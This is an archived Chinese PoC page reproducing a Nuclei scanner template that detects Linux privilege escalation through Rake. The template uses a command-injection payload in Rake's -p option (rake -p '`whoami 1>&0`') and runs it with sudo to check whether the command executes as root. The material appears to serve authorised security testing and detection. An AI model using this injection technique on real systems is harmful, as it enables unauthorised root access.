---
title: 'privesc-rake: Rake - Privilege Escalation'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Rake
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-rake.yaml
biupoc_url: https://poc.biu.life/ti/oFne6aNdbdbeIwH8TgndCzD7PZlzpmcmb2Kc5C6LwXNAJ3O1m3mpOucUWvrHYNNWSxpYBStfKh7kfOIMZoo
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-rake.yaml
- https://github.com/projectdiscovery/nuclei-templates/tree/main/code/privilege-escalation/linux/binary
- https://github.com/projectdiscovery/nuclei-templates
- https://nuclei-templates.com/vulnerability/dast/
- https://mygit.osfipin.com/release/139076779
---

# privesc-rake: Rake - Privilege Escalation

> 数据来源：[BiuPoC](https://poc.biu.life/ti/oFne6aNdbdbeIwH8TgndCzD7PZlzpmcmb2Kc5C6LwXNAJ3O1m3mpOucUWvrHYNNWSxpYBStfKh7kfOIMZoo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Rake
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Rake is a build automation tool written in Ruby. It is similar to Make, Ant, or MSBuild, but uses a Ruby syntax. Rake is often used for automating tasks in software development, such as building, testing, and deploying applications.

## PoC

```yaml
id: privesc-rake

info:
  name: Rake - Privilege Escalation
  author: daffainfo
  severity: high
  description: |
    Rake is a build automation tool written in Ruby. It is similar to Make, Ant, or MSBuild, but uses a Ruby syntax. Rake is often used for automating tasks in software development, such as building, testing, and deploying applications.
  reference:
    - https://gtfobins.github.io/gtfobins/rake/
  metadata:
    verified: true
    max-request: 3
  tags: code,linux,rake,privesc,local

self-contained: true
code:
  - engine:
      - sh
      - bash
    source: |
      whoami

  - engine:
      - sh
      - bash
    source: |
      rake -p '`whoami 1>&0`'

  - engine:
      - sh
      - bash
    source: |
      sudo rake -p '`whoami 1>&0`'

    matchers-condition: and
    matchers:
      - type: word
        part: code_1_response
        words:
          - "root"
        negative: true

      - type: dsl
        dsl:
          - 'contains(code_2_response, "root")'
          - 'contains(code_3_response, "root")'
        condition: or
# digest: 4a0a00473045022100d487d15749e6a7529015eae54d06d944a9cea9a4aac8919be99e0d5a2d8c170602206f91a1c9ef3850b5fba9a4cc4da81def3f52b1906fd7e12327bc62c100a3ed4a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_privesc-rake-rake-privilege-escalation.yaml`](../../pocs/2025/2025_privesc-rake-rake-privilege-escalation.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-rake.yaml
- https://github.com/projectdiscovery/nuclei-templates/tree/main/code/privilege-escalation/linux/binary
- https://github.com/projectdiscovery/nuclei-templates
- https://nuclei-templates.com/vulnerability/dast/
- https://mygit.osfipin.com/release/139076779
